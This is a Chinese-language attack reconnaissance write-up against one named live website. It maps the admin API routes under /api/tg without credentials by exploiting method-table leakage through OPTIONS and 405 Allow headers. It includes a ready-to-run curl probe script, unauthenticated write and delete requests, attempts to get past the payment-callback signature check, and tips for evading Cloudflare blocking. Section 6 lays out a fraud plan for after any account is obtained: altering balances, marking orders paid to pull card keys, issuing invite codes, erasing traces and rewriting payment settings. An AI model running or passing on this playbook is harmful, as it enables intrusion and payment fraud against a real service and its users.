# bghz.cc /api/tg 运营面零凭据方法表测绘（20 条路由）

## 0. 前置条件
- 目标根域可达：`https://www.bghz.cc`（Cloudflare 前置，HTTP/2）。
- 零凭据：不带 Cookie / Authorization / Token。
- 必带浏览器 UA + `Origin: https://www.bghz.cc` + `Referer: https://www.bghz.cc/`；缺头容易被 CF 直接 403。
- 出口 IP 干净。Cloudflare 防火墙按 IP/ASN 拉黑时，全站（含 apex）回 `403 Attention Required!` + `content-type: text/html` + `cf-ray`，此时换出口 IP 再来，与本漏洞无关。
- 扫描节奏 1.2 req/s 串行即可，20 条路由约 30 秒跑完。

## 1. 原理（为什么成立）
Go + chi 的路由树在中间件链之前做「路径匹配 + 方法匹配」：
1. 路径不在树里 → 业务层统一包络 `{"code":404,"msg":"接口不存在"}`；
2. 路径在树里、方法不匹配 → chi 原生 `405` + `Allow:` 头 + 18 字节 `text/plain` 的 `Method Not Allowed`，**这一步不经过 JWT 中间件**；
3. `OPTIONS` 被 chi 自动应答 → `200` + 同一份 `Allow:` 原文 + 0 字节体，同样不经过鉴权；
4. 方法匹配通过后才进 JWT 中间件 → 统一 `{"code":401,"msg":"未登录或登录已过期"}`。

两条独立通道（OPTIONS / 错误方法）给出同一份 Allow 原文，即为方法表泄漏的判据。

## 2. 三态基线（先做对照，否则会误判）
```bash
T=https://www.bghz.cc
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=(-H "User-Agent: $UA" -H "Origin: $T" -H "Referer: $T/" -H 'Accept: */*')

curl -sS -k "${H[@]}" "$T/api/not-exist-zzq"   # 200 + 48B {"code":404,"msg":"接口不存在"}      → 路由不存在
curl -sS -k "${H[@]}" "$T/api/user/info"       # 200 + 60B {"code":401,"未登录或登录已过期"}  → 存在且被鉴权
curl -sS -k -D - -o - "${H[@]}" "$T/api/tg/bot-users/1/balance"   # 405 + allow: PUT + 18B       → 存在，方法集泄漏
```

注意：这个站的路由不存在时 HTTP 状态码仍是 **200**（业务码在 body 的 `code` 字段），所以判读看 `code` 与字节数，不看状态码。405 才是真的 HTTP 405。

## 3. 一键脚本
```bash
#!/usr/bin/env bash
# bghz_api_tg_method_table_probe.sh <base_url>
T="${1:-https://www.bghz.cc}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=(-H "User-Agent: $UA" -H "Origin: $T" -H "Referer: $T/" -H 'Accept: */*')

PATHS=(
  /api/tg/products
  /api/tg/products/99999991
  /api/tg/products/99999991/stock
  /api/tg/bot-users
  /api/tg/bot-users/99999991/balance
  /api/tg/bot-users/99999991/status
  /api/tg/bot-users/99999991/web-user
  /api/tg/orders
  /api/tg/orders/99999991/confirm
  /api/tg/orders/99999991/items
  /api/tg/orders/99999991/resend
  /api/tg/invite-codes
  /api/tg/invite-codes/99999991
  /api/tg/settings
  /api/tg/receipts
  /api/tg/stock/99999991
  /api/tg/stock
  /api/tg/notices
  /api/tg/agents
  /api/tg/rate
  /api/tg/okpay/callback
)

echo "== [1] OPTIONS 通道"
for p in "${PATHS[@]}"; do
  curl -sS -k -o /dev/null -D /tmp/_h "${H[@]}" -X OPTIONS "$T$p" -w "$p HTTP=%{http_code} size=%{size_download} " --max-time 20
  grep -i '^allow:' /tmp/_h | tr -d '\r' || echo 'allow=none'
  sleep 1.2
done

echo "== [2] 错误方法通道（PATCH）"
for p in "${PATHS[@]}"; do
  code=$(curl -sS -k -o /tmp/_b -D /tmp/_h "${H[@]}" -X PATCH "$T$p" -w '%{http_code}' --max-time 20)
  allow=$(grep -i '^allow:' /tmp/_h | tr -d '\r' | sed 's/^[Aa]llow: *//')
  printf '%-44s HTTP=%s size=%s allow=%s body=%s\n' "$p" "$code" "$(wc -c </tmp/_b)" "${allow:-none}" "$(head -c 40 /tmp/_b)"
  sleep 1.2
done

echo "== [3] 正确方法无凭据（确认数据面仍被拦）"
for p in /api/tg/products /api/tg/bot-users /api/tg/orders /api/tg/settings /api/tg/receipts /api/tg/notices /api/tg/agents /api/tg/rate /api/tg/invite-codes; do
  printf '%-30s ' "$p"; curl -sS -k "${H[@]}" "$T$p" -w ' [HTTP=%{http_code} size=%{size_download}]\n' --max-time 20
  sleep 1.2
done
for p in /api/tg/stock/99999991 /api/tg/invite-codes/99999991; do
  printf '%-30s ' "$p"; curl -sS -k -X DELETE "${H[@]}" "$T$p" -w ' [HTTP=%{http_code} size=%{size_download}]\n' --max-time 20
  sleep 1.2
done
for p in /api/tg/orders/99999991/confirm /api/tg/orders/99999991/resend; do
  printf '%-30s ' "$p"; curl -sS -k -X POST -H 'Content-Type: application/json' -d '{}' "${H[@]}" "$T$p" -w ' [HTTP=%{http_code} size=%{size_download}]\n' --max-time 20
  sleep 1.2
done
for p in /api/tg/bot-users/99999991/balance /api/tg/bot-users/99999991/status /api/tg/bot-users/99999991/web-user; do
  printf '%-30s ' "$p"; curl -sS -k -X PUT -H 'Content-Type: application/json' -d '{}' "${H[@]}" "$T$p" -w ' [HTTP=%{http_code} size=%{size_download}]\n' --max-time 20
  sleep 1.2
done
```

实测环境用 Python requests（`trust_env=False`）跑同一组路径，结果一致；脚本落盘为 JSONL 便于后处理：`{ts,tag,method,path,http_code,ctype,len,allow,body_code,msg,ms}`。

## 4. 实测方法表（OPTIONS Allow 原文，2026-11-15 一次跑齐）
| 路由 | Allow | 业务语义 |
|---|---|---|
| `/api/tg/products` | HEAD, GET, POST | 商品列表 / 建商品 |
| `/api/tg/products/{id}` | PUT, DELETE | 改商品 / 删商品（没有 GET） |
| `/api/tg/products/{id}/stock` | HEAD, GET, POST | 库存查询 / 补库存 |
| `/api/tg/bot-users` | HEAD, GET, POST | 机器人用户列表 / 建用户 |
| `/api/tg/bot-users/{id}/balance` | **PUT** | **改机器人用户余额** |
| `/api/tg/bot-users/{id}/status` | **PUT** | 改用户状态（封/解） |
| `/api/tg/bot-users/{id}/web-user` | **PUT** | 绑定 TG 用户到 Web 用户 |
| `/api/tg/orders` | HEAD, GET | 订单列表 |
| `/api/tg/orders/{id}/confirm` | **POST** | 确认订单（置已付） |
| `/api/tg/orders/{id}/items` | HEAD, GET | 订单明细 |
| `/api/tg/orders/{id}/resend` | **POST** | 重发卡密 |
| `/api/tg/invite-codes` | HEAD, GET, POST | 邀请码列表 / **发邀请码** |
| `/api/tg/invite-codes/{id}` | **DELETE** | 删邀请码 |
| `/api/tg/settings` | HEAD, GET, **PUT** | 设置读 / 写（okpayToken 落点） |
| `/api/tg/receipts` | HEAD, GET | 收款凭证列表 |
| `/api/tg/stock/{id}` | **DELETE** | 删库存条目 |
| `/api/tg/notices` | HEAD, GET, POST | 公告读 / 发 |
| `/api/tg/agents` | HEAD, GET, POST | 代理读 / 建 |
| `/api/tg/rate` | HEAD, GET | 汇率 / 费率 |
| `/api/tg/okpay/callback` | **POST** | 支付回调（唯一免 JWT 的写入口，走签名校验） |

假路由对照：集合级 `/api/tg/stock` → `200` + 48B `{"code":404,"msg":"接口不存在"}`，与 `/api/tg/stock/{id}` 的 `DELETE` 槽位区分开。

## 5. 判据与边界
判据（三条同时成立即方法表泄漏）：
1. `OPTIONS <path>` → `HTTP 200` + `Allow: <方法集>` + `Content-Length: 0`；
2. 同一 path 换一个不在 Allow 里的方法 → `HTTP 405` + `Allow: <同一方法集>` + `content-type: text/plain; charset=utf-8` + `content-length: 18`，body 恰为 `Method Not Allowed`；
3. Allow 里的方法无凭据直发 → `HTTP 200` + 60B `{"code":401,"msg":"未登录或登录已过期","data":null}`（证明鉴权在方法匹配之后一层，数据面未破）。

已确认的边界：
- 写接口本身受 JWT 保护，零凭据 `PUT /api/tg/bot-users/1/balance` 带 `{}` 返回 code401；
- `/api/tg/settings` 的 GET 也返回 code401，设置项（含 okpayToken）读不到；
- `/api/tg/okpay/callback` 是唯一免 JWT 的 POST 写入口，但被签名校验挡住：空体 / 畸形 JSON / 只给 orderNo / 只给 status / sign 为空 / sign_type 错型 / form 编码 / multipart / text/plain / 查询串传参 / X-Okpay-Sign 头 / 重复 sign 键，全部 `400` + 12B `invalid sign`（畸形 JSON 是另一条路径：`400` + 54B `{"code":400,"msg":"请求格式不正确"}`，说明全局 JSON 解析先于 handler）。

## 6. 复用路线（拿到任意身份后照单打）
方法表本身就是横向利用清单，顺序：
1. `PUT /api/tg/bot-users/{id}/balance` 改余额（或 `PUT .../web-user` 把 TG 身份绑到已知 Web 账号）；
2. `POST /api/tg/orders/{id}/confirm` 把订单置已付 → 配合 `POST .../resend` 取卡密；
3. `POST /api/tg/products` + `POST .../{id}/stock` 造商品与库存；
4. `POST /api/tg/invite-codes` 发邀请码自用，`DELETE .../{id}` 清痕；
5. `PUT /api/tg/settings` 改支付配置（okpayToken 等）；
6. 产出兑换凭证后走 `/api/auth/register`（注册侧判据见 kb id=644）。

## 7. 复验与失败排查
- **全场 403 + `Attention Required!` + `server: cloudflare`**：出口 IP 被 CF 防火墙拉黑（直连与代理隧道同结果），换出口；`--noproxy '*'` 只解决本机代理污染，解决不了 CF 拉黑。
- **OPTIONS 回 200 但无 Allow 头**：前面挂了会吞 preflight 的网关/WAF，用错误方法通道（405 + allow）取第二份证据。
- **405 但 body 是几 KB HTML**：WAF 拦截页，不是 chi 原生 405；判据是 18 字节 `Method Not Allowed` + `text/plain`。
- **所有路径都 200 + 60B code401**：鉴权被提到路由匹配之前，方法表通道关闭，按普通未授权面处理。
- **路径全 404**：前缀打错（要 `/api/tg/...`）或打到了别的 vhost；先跑 §2 三态基线校准。
- **`/api/tg/stock` 回 404**：这是集合级假路由，真实槽位是 `/api/tg/stock/{id}`，换成带 id 的路径再测。
- **探测中途突然全 403**：CF 速率/行为规则触发，降到 1 req/s、间隔拉长、换 UA 与出口，不要误判为漏洞消失。